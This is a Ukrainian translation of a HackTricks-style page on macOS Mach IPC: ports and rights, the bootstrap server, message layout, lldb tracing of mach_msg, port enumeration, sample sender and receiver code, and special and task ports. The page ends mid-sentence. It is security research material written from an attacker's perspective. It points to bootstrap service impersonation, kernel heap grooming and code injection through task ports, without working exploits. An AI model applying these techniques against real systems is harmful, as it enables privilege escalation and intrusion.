# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - міжпроцесна комунікація

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Обмін повідомленнями Mach через порти

### <span class="translation-source-anchor" id="basic-information"></span>Основні відомості

Mach використовує **задачі** як **найменшу одиницю** спільного використання ресурсів, і кожна задача може містити **кілька потоків**. Ці **задачі та потоки відповідають процесам і потокам POSIX у співвідношенні 1:1**.

Обмін між задачами відбувається через механізм міжпроцесної комунікації Mach (IPC), який використовує односпрямовані канали зв’язку. **Повідомлення передаються між портами**, які діють як своєрідні **черги повідомлень** під керуванням ядра.

**Порт** — це **базовий** елемент Mach IPC. Його можна використовувати, щоб **надсилати й отримувати повідомлення**.

Кожен процес має **таблицю IPC**, у якій можна знайти **порти Mach цього процесу**. Ім’я порту Mach насправді є числом (вказівником на об’єкт ядра).

Процес також може передати ім’я порту з певними правами **іншій задачі**, і ядро додасть відповідний запис до **таблиці IPC іншої задачі**.

### <span class="translation-source-anchor" id="port-rights"></span>Права на порт

Права на порт визначають, які операції може виконувати задача, і є ключовими для такого обміну. Можливі **права на порт** ([визначення звідси](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **Право на отримання** дає змогу отримувати повідомлення, надіслані до порту. Порти Mach — це черги MPSC (multiple-producer, single-consumer — багато відправників, один отримувач), а це означає, що в усій системі для кожного порту може існувати лише **одне право на отримання** (на відміну від каналів pipe, де кілька процесів можуть одночасно мати файлові дескриптори кінця одного каналу, призначеного для читання).
  - **Задача з правом на отримання** може отримувати повідомлення та **створювати права на надсилання**, які дають змогу надсилати повідомлення. Спочатку лише **власна задача має право на отримання для свого порт**у.
  - Якщо власник права на отримання **завершує роботу** або анулює це право, **право на надсилання стає непридатним (мертвим ім’ям).**
- **Право на надсилання** дає змогу надсилати повідомлення до порту.
  - Право на надсилання можна **клонувати**, тож задача, яка ним володіє, може створити його копію та **надати її третій задачі**.
  - Зверніть увагу, що **права на порт** також можна **передавати** через повідомлення Mach.
- **Право на одноразове надсилання** дає змогу надіслати до порту одне повідомлення, після чого зникає.
  - Це право **не можна** **клонувати**, але його можна **перемістити**.
- **Право на набір портів** позначає _набір портів_, а не окремий порт. Вилучення повідомлення з черги набору портів вилучає повідомлення з одного з портів, що входять до нього. Набори портів можна використовувати для одночасного прослуховування кількох портів, подібно до `select`/`poll`/`epoll`/`kqueue` в Unix.
- **Мертве ім’я** — це не право на порт, а лише заповнювач. Коли порт знищується, усі наявні права на нього перетворюються на мертві імена.

**Задачі можуть передавати іншим права SEND**, даючи їм змогу надсилати повідомлення у відповідь. **Права SEND також можна клонувати, тож задача може створити копію права й надати її третій задачі**. Це разом із процесом-посередником, відомим як **bootstrap-сервер**, забезпечує ефективний обмін між задачами.

### <span class="translation-source-anchor" id="file-ports"></span>Файлові порти

Файлові порти дають змогу інкапсулювати файлові дескриптори в портах Mach (за допомогою прав на порт Mach). Можна створити `fileport` із заданого файлового дескриптора за допомогою `fileport_makeport` та створити файловий дескриптор з `fileport` за допомогою `fileport_makefd`.

### <span class="translation-source-anchor" id="встановлення-комунікації"></span><span class="translation-source-anchor" id="establishing-a-communication"></span>Установлення зв’язку

Як зазначалося раніше, права можна передавати через повідомлення Mach, однак **неможливо передати право, не маючи вже права** на надсилання повідомлення Mach. То як установлюється перший зв’язок?

Для цього залучається **bootstrap-сервер** (**launchd** у mac): **кожен може отримати право SEND на bootstrap-сервер**, тому в нього можна запросити право надіслати повідомлення іншому процесу:

1. Задача **A** створює **новий порт**, отримуючи **право RECEIVE** на нього.
2. Задача **A**, яка є власником права RECEIVE, **створює право SEND для порту**.
3. Задача **A** установлює **з’єднання** з **bootstrap-сервером** і **передає йому право SEND** для порту, створеного на початку.
   - Пам’ятайте, що кожен може отримати право SEND на bootstrap-сервер.
4. Задача A надсилає bootstrap-серверу повідомлення `bootstrap_register`, щоб **пов’язати заданий порт з іменем**, наприклад `com.apple.taska`
5. Задача **B** звертається до **bootstrap-сервера**, щоб виконати **пошук сервісу** за іменем (`bootstrap_lookup`). Щоб bootstrap-сервер міг відповісти, задача B передає йому **право SEND на порт, який вона створила раніше**, у повідомленні пошуку. Якщо пошук успішний, **сервер дублює право SEND**, отримане від задачі A, і **передає його задачі B**.
   - Пам’ятайте, що кожен може отримати право SEND на bootstrap-сервер.
6. Маючи це право SEND, **задача B** може **надіслати** **повідомлення** **задачі A**.
7. Для двостороннього зв’язку задача **B** зазвичай створює новий порт із правом **RECEIVE** та правом **SEND**, а потім надає **право SEND задачі A**, щоб та могла надсилати повідомлення ЗАДАЧІ B (двосторонній зв’язок).

Bootstrap-сервер **не може перевірити справжність** імені сервісу, на яке претендує задача. Це означає, що **задача** потенційно може **видавати себе за будь-яку системну задачу**, наприклад неправдиво **заявити, що має ім’я сервісу авторизації**, а потім схвалювати кожен запит.

Тому Apple зберігає **імена сервісів, що постачаються із системою**, у захищених конфігураційних файлах, розташованих у каталогах **під захистом SIP**: `/System/Library/LaunchDaemons` і `/System/Library/LaunchAgents`. Разом з іменем кожного сервісу **також зберігається пов’язаний із ним виконуваний файл**. Bootstrap-сервер створює та утримує **право RECEIVE для кожного з цих імен сервісів**.

Для цих попередньо визначених сервісів **процес пошуку дещо відрізняється**. Коли виконується пошук за іменем сервісу, launchd динамічно запускає сервіс. Новий порядок дій такий:

- Задача **B** ініціює **пошук** за іменем сервісу через bootstrap-сервер.
- **launchd** перевіряє, чи запущена задача, і, якщо ні, **запускає** її.
- Задача **A** (сервіс) виконує **реєстрацію в bootstrap-сервері** (`bootstrap_check_in()`). На цьому етапі **bootstrap**-сервер створює право SEND, зберігає його та **передає право RECEIVE задачі A**.
- launchd дублює **право SEND і надсилає його задачі B**.
- Задача **B** створює новий порт із правом **RECEIVE** та правом **SEND**, а потім надає **право SEND задачі A** (сервісу), щоб та могла надсилати повідомлення ЗАДАЧІ B (двосторонній зв’язок).

Однак цей процес застосовується лише до попередньо визначених системних задач. Несистемні задачі й надалі працюють так, як було описано спочатку, що потенційно може дозволити видавати себе за іншу задачу.

> [!CAUTION]
> Тому launchd у жодному разі не має аварійно завершувати роботу, інакше аварійно завершиться робота всієї системи.

### <span class="translation-source-anchor" id="a-mach-message"></span>Повідомлення Mach

[Докладніша інформація тут](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

Функція `mach_msg`, яка, по суті, є системним викликом, використовується для надсилання й отримання повідомлень Mach. Першим аргументом функції має бути повідомлення, яке потрібно надіслати. Це повідомлення має починатися зі структури `mach_msg_header_t`, після якої йде власне вміст повідомлення. Структуру визначено так:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

Процеси, що мають _**право на отримання**_, можуть отримувати повідомлення через порт Mach. Натомість **відправникам** надається _**право на надсилання**_ або _**право на одноразове надсилання**_. Право на одноразове надсилання дає змогу надіслати лише одне повідомлення, після чого стає недійсним.<sup>[[11]](#references)</sup>

Початкове поле **`msgh_bits`** є бітовою маскою:

- Перший біт (найстарший) вказує, що повідомлення є складним (докладніше про це нижче)
- Третій і четвертий біти використовує ядро
- **5 молодших бітів 2-го байта** можна використовувати для **voucher** — іншого типу порту для надсилання комбінацій ключів і значень.
- **5 молодших бітів 3-го байта** можна використовувати для **локального порту**
- **5 молодших бітів 4-го байта** можна використовувати для **віддаленого порту**

Типи, які можна вказати для voucher, локального та віддаленого портів (із [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Наприклад, `MACH_MSG_TYPE_MAKE_SEND_ONCE` можна використати, щоб **вказати**, що для цього порту слід створити й передати **право** **одноразового надсилання**. Також можна вказати `MACH_PORT_NULL`, щоб позбавити одержувача можливості відповісти.

Щоб забезпечити простий **двосторонній зв’язок**, процес може вказати **порт Mach** у **заголовку повідомлення** Mach — _порт відповіді_ (**`msgh_local_port`**), через який **одержувач** повідомлення може **надіслати відповідь** на нього.

> [!TIP]
> Зауважте, що такий двосторонній зв’язок використовується в повідомленнях XPC, на які очікується відповідь (`xpc_connection_send_message_with_reply` і `xpc_connection_send_message_with_reply_sync`). Але, як пояснювалося раніше, для двостороннього зв’язку **зазвичай створюють різні порти**.

Інші поля заголовка повідомлення:

- `msgh_size`: розмір усього пакета.
- `msgh_remote_port`: порт, через який надсилається це повідомлення.
- `msgh_voucher_port`: [ваучери Mach](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id`: ідентифікатор цього повідомлення, який інтерпретує одержувач.

> [!CAUTION]
> Зауважте, що **повідомлення Mach надсилаються через `mach port`** — вбудований у ядро Mach канал зв’язку з **одним одержувачем** і **кількома відправниками**. **Кілька процесів** можуть **надсилати повідомлення** до порту Mach, але в кожен момент часу з нього може **читати лише один процес**.

Повідомлення складаються із заголовка **`mach_msg_header_t`**, за яким ідуть **тіло** й **трейлер** (якщо він є); повідомлення також може надавати право відповісти на нього. У таких випадках ядру потрібно лише передати повідомлення від одного завдання іншому.

**Трейлер** — це **інформація, яку ядро додає до повідомлення** (користувач не може її встановити). Її можна запросити під час отримання повідомлення за допомогою прапорців `MACH_RCV_TRAILER_<trailer_opt>` (можна запитувати різні відомості).

#### <span class="translation-source-anchor" id="complex-messages"></span>Складні повідомлення

Однак існують і **складніші** повідомлення, наприклад ті, що передають додаткові права на порти або надають спільний доступ до пам’яті. У таких випадках ядро також має передати ці об’єкти одержувачу. Для цього встановлюється старший біт поля заголовка `msgh_bits`.

Можливі дескриптори для передавання визначено в [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

У 32-бітних системах усі дескриптори мають розмір 12 байтів, а тип дескриптора міститься в 11-му байті. У 64-бітних системах їхні розміри різняться.

> [!CAUTION]
> Ядро скопіює дескриптори з одного завдання до іншого, але спочатку **створить копію в пам’яті ядра**. Цей прийом, відомий як «Feng Shui», використовували в кількох експлойтах, щоб змусити **ядро копіювати дані у власній пам’яті**: для цього процес надсилає дескриптори самому собі. Потім процес може отримати повідомлення (ядро звільнить їх).
>
> Також можна **надіслати права на порт вразливому процесу**, і ці права просто з’являться в ньому (навіть якщо він їх не обробляє).

### <span class="translation-source-anchor" id="mac-ports-apis"></span>API портів Mac

Зверніть увагу, що порти пов’язані з простором імен завдання, тому під час створення або пошуку порту також виконується запит до цього простору імен (докладніше в `mach/mach_port.h`):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: **Створити** порт.
  - `mach_port_allocate` також може створити **набір портів**: право на отримання повідомлень через групу портів. Щоразу під час отримання повідомлення вказується порт, з якого воно надійшло.
- `mach_port_allocate_name`: Змінити ім’я порту (за замовчуванням — 32-бітне ціле число)
- `mach_port_names`: Отримати імена портів цільового завдання
- `mach_port_type`: Отримати права завдання щодо імені
- `mach_port_rename`: Перейменувати порт (подібно до dup2 для файлових дескрипторів)
- `mach_port_allocate`: Виділити новий RECEIVE, PORT_SET або DEAD_NAME
- `mach_port_insert_right`: Створити нове право на порт, для якого у вас є RECEIVE
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: Функції, які використовують для **надсилання й отримання повідомлень Mach**. Версія з перезаписом дає змогу вказати інший буфер для отримання повідомлення (інша версія просто повторно використовує той самий буфер).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>Налагодження mach_msg

Оскільки функції **`mach_msg`** і **`mach_msg_overwrite`** використовують для надсилання й отримання повідомлень, точка зупинки на них дасть змогу переглядати надіслані й отримані повідомлення.

Наприклад, почніть налагоджувати будь-яку програму, яку можете налагоджувати: вона завантажить **`libSystem.B`, що використовуватиме цю функцію**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

Щоб отримати аргументи **`mach_msg`**, перевірте регістри. Ось ці аргументи (з [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Отримайте значення з реєстрів:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

Перевірте заголовок повідомлення, звіривши перший аргумент:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Такий тип `mach_msg_bits_t` дуже поширений, оскільки дає змогу надіслати відповідь.

### <span class="translation-source-anchor" id="перерахування-портів"></span><span class="translation-source-anchor" id="enumerate-ports"></span>Перелічення портів

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

**Назва** — це назва, яку порту надано за замовчуванням (зверніть увагу, як вона **зростає** в перших 3 байтах). **`ipc-object`** — це **обфускований** унікальний **ідентифікатор** порту.\
Також зверніть увагу, що порти, які мають лише право **`send`**, **ідентифікують власника** порту (назва порту + pid).\
Також зверніть увагу на використання **`+`** для позначення **інших задач, підключених до того самого порту**.

За допомогою [**procesxp**](https://www.newosxbook.com/tools/procexp.html) також можна переглянути **назви зареєстрованих сервісів** (для цього потрібно вимкнути SIP через необхідність використання `com.apple.system-task-port`):

```
procesp 1 ports
```

Ви можете встановити цей інструмент в iOS, завантаживши його з [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)

### <span class="translation-source-anchor" id="code-example"></span>Приклад коду

Зверніть увагу, як **відправник** **виділяє** порт, створює **право на надсилання** для імені `org.darlinghq.example` і передає його **серверу bootstrap**, тоді як відправник запитує **право на надсилання** для цього імені та використовує його, щоб **надіслати повідомлення**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>Привілейовані порти

Деякі спеціальні порти дають задачі змогу **виконувати певні чутливі дії або отримувати доступ до певних чутливих даних**, якщо вона має щодо них права **SEND**. Ці порти цікаві з погляду атакувальника як через їхні можливості, так і через можливість **передавати права SEND між задачами**.

### <span class="translation-source-anchor" id="host-special-ports"></span>Спеціальні порти хоста

Ці порти позначаються числами.

Права **SEND** можна отримати викликом **`host_get_special_port`**, а права **RECEIVE** — викликом **`host_set_special_port`**. Однак для обох викликів потрібен порт **`host_priv`**, доступ до якого має лише root. Крім того, раніше root міг викликати **`host_set_special_port`** і захопити довільний порт, що давало змогу, наприклад, обійти перевірку підпису коду, захопивши `HOST_KEXTD_PORT` (тепер SIP запобігає цьому).

Вони поділяються на 2 групи: **перші 7 портів належать ядру**: порт 1 — `HOST_PORT`, порт 2 — `HOST_PRIV_PORT`, порт 3 — `HOST_IO_MASTER_PORT`, а порт 7 — `HOST_MAX_SPECIAL_KERNEL_PORT`.\
Порти **починаючи з** номера **8** **належать системним демонам**; їхні оголошення можна знайти в [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Порт хоста**: якщо процес має щодо цього порту права **SEND**, він може отримувати **інформацію** про **систему**, викликаючи такі процедури:
  - `host_processor_info`: отримати інформацію про процесор
  - `host_info`: отримати інформацію про хост
  - `host_virtual_physical_table_info`: таблиця віртуальних/фізичних сторінок (потрібен MACH_VMDEBUG)
  - `host_statistics`: отримати статистику хоста
  - `mach_memory_info`: отримати схему розміщення пам’яті ядра
- **Привілейований порт хоста**: процес із правом **SEND** щодо цього порту може виконувати **привілейовані дії**, як-от перегляд даних завантаження або спроба завантажити розширення ядра. Щоб отримати цей дозвіл, **процес повинен працювати від імені root**.
  - Крім того, для виклику API **`kext_request`** потрібні додаткові права **`com.apple.private.kext*`**, які надаються лише бінарним файлам Apple.
  - Інші процедури, які можна викликати:
    - `host_get_boot_info`: отримати `machine_boot_info()`
    - `host_priv_statistics`: отримати привілейовану статистику
    - `vm_allocate_cpm`: виділити неперервну фізичну пам’ять
    - `host_processors`: право надсилання до процесорів хоста
    - `mach_vm_wire`: зробити пам’ять резидентною
  - Оскільки **root** може отримати цей дозвіл, він може викликати `host_set_[special/exception]_port[s]`, щоб **захопити спеціальні порти хоста або порти винятків**.

**Переглянути всі спеціальні порти хоста** можна за допомогою такої команди:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="спеціальні-порти-task"></span><span class="translation-source-anchor" id="task-special-ports"></span>Спеціальні порти задачі

Це порти, зарезервовані для добре відомих служб. Їх можна отримати або встановити, викликавши `task_[get/set]_special_port`. Їх можна знайти в `task_special_ports.h`:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

Звідси [тут](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[право надсилання task-self]: Порт, який використовується для керування цим завданням. Через нього надсилають повідомлення, що впливають на завдання. Цей порт повертає **mach_task_self (див. «Порти завдань» нижче)**.
- **TASK_BOOTSTRAP_PORT**\[право надсилання bootstrap]: Bootstrap-порт завдання. Через нього надсилають повідомлення із запитами на повернення портів інших системних служб.
- **TASK_HOST_NAME_PORT**\[право надсилання host-self]: Порт, який використовується для запиту інформації про хост, що містить завдання. Цей порт повертає **mach_host_self**.
- **TASK_WIRED_LEDGER_PORT**\[право надсилання ledger]: Порт, що позначає джерело, з якого це завдання отримує закріплену в пам’яті пам’ять ядра.
- **TASK_PAGED_LEDGER_PORT**\[право надсилання ledger]: Порт, що позначає джерело, з якого це завдання отримує пам’ять із посторінковим керуванням за замовчуванням.

### <span class="translation-source-anchor" id="task-ports"></span>Порти завдань

Спочатку в Mach не було «процесів» — були «завдання», які розглядалися радше як контейнери потоків. Коли Mach об’єднали з BSD, **кожне завдання зіставили з процесом BSD**. Тому кожен процес BSD має все необхідне, щоб бути процесом, а кожне завдання Mach також має власні внутрішні механізми (за винятком неіснуючого pid 0, який є `kernel_task`).

Із цим пов’язані дві дуже цікаві функції:<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: Отримати право SEND для порту завдання, пов’язаного із зазначеним `pid`, і надати його вказаному `target_task_port` (зазвичай це завдання-викликач, яке використало `mach_task_self()`, але це може бути й порт із правом SEND для іншого завдання).
- `pid_for_task(task, &pid)`: Маючи право SEND для завдання, з’ясувати, з яким PID пов’язане це завдання.

Щоб виконувати дії в межах завдання, йому потрібне право `SEND` для самого себе, яке воно отримує викликом `mach_task_self()` (ця функція використовує `task_self_trap` (28)). Маючи цей дозвіл, завдання може виконувати різні дії, зокрема:

- `task_threads`: Отримати право SEND для всіх портів потоків завдання
- `task_info`: Отримати інформацію про завдання
- `task_suspend/resume`: Призупинити або відновити завдання
- `task_[get/set]_special_port`
- `thread_create`: Створити потік
- `task_[get/set]_state`: Керувати станом завдання
- а інші можливості можна знайти в [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> Зверніть увагу: право SEND для порту **іншого завдання** дає змогу виконувати такі дії над цим завданням.

Крім того, порт завдання є також портом **`vm_map`**, який дає змогу викликачеві **читати пам’ять завдання та маніпулювати нею** за допомогою таких функцій, як `vm_read()` і `vm_write()`. Це означає, що завдання з правом SEND для порту іншого завдання може **ін’єктувати код у це завдання**.

Пам’ятайте: оскільки **ядро теж є завданням**, той, хто здобуде **дозвіл SEND** для **`kernel_task`**, зможе змусити ядро виконати будь-що (джейлбрейк).

- Викличте `mach_task_self()`, щоб **отримати ім’я** цього порту для завдання-викликача. Цей порт **успадковується** лише під час **`exec()`**; нове завдання, створене за допомогою `fork()`, отримує новий порт завдання (як особливий випадок, завдання також отримує новий порт завдання після `exec()`у suid-бінарному файлі). Єдиний спосіб створити завдання й отримати його порт — виконати [«танець обміну портами»](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) під час виконання `fork()`.
- Ось обмеження доступу до порту (з `macos_task_policy` у бінарному файлі `AppleMobileFileIntegrity`):
